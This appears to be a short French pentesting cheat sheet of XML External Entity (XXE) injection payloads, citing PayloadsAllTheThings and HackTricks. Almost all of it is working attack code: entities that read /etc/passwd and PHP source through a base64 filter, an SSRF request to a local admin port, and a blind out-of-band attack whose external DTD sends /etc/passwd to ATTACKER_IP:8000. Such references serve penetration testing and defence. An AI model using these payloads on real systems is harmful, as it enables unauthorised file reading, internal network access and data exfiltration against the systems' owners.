# XML External Entity (XXE)

> Références complètes : [PayloadsAllTheThings - XXE](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection) · [HackTricks - XXE](https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity)

## 1. Lecture de fichier classique (In-Band)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>
```

## 2. Lecture PHP via Wrapper Base64 (évite les erreurs XML sur caractères spéciaux)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">
]>
<root><data>&xxe;</data></root>
```

## 3. SSRF via XXE
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/admin">
]>
<root><data>&xxe;</data></root>
```

## 4. Blind XXE (Out-of-Band via DTD externe)
Payload XML envoyé :
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://ATTACKER_IP:8000/evil.dtd">
  %xxe;
]>
<root></root>
```
Fichier `evil.dtd` hébergé sur `ATTACKER_IP:8000` :
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER_IP:8000/?d=%file;'>">
%eval;
%exfil;
```
